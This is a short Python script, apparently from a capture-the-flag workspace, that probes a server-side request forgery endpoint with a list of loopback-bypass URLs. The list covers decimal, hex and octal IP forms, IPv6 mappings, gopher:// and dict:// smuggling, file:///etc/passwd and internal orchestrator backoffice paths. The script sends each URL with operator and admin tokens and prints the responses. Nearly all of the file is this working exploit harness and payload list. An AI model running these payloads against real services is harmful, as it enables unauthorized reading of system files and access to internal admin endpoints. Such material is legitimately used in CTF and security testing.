import sys,time,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
admin=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
targets=[
 "http://127.0.0.1:9000/config",
 "http://localhost:9000/config",
 "http://127.1:9000/config",
 "http://0:9000/config",
 "http://0.0.0.0:9000/config",
 "http://2130706433:9000/config",
 "http://0x7f000001:9000/config",
 "http://0177.0.0.1:9000/config",
 "http://127.0.0.2:9000/config",
 "http://[::1]:9000/config",
 "http://[::ffff:127.0.0.1]:9000/config",
 "http://orchestrator:3000/dashboard",
 "http://orchestrator:3000/backoffice",
 "file:///etc/passwd",
 "gopher://127.1:9000/_GET%20/config%20HTTP/1.0%0d%0a%0d%0a",
 "dict://127.1:9000/config",
 "ftp://127.1:9000/",
 "data:text/plain,hello",
]
print("=== operator token ===", flush=True)
for u in targets:
    st,b=probe(u, token("operator"))
    print(f"{u:55} -> {st} {b[:200]!r}", flush=True)
    time.sleep(0.45)
print("=== admin token ===", flush=True)
for u in ["http://127.0.0.1:9000/config","http://localhost:9000/config","http://127.1:9000/config","http://2130706433:9000/config","file:///etc/passwd","http://orchestrator:3000/backoffice"]:
    st,b=probe(u, admin)
    print(f"{u:55} -> {st} {b[:200]!r}", flush=True)
    time.sleep(0.45)
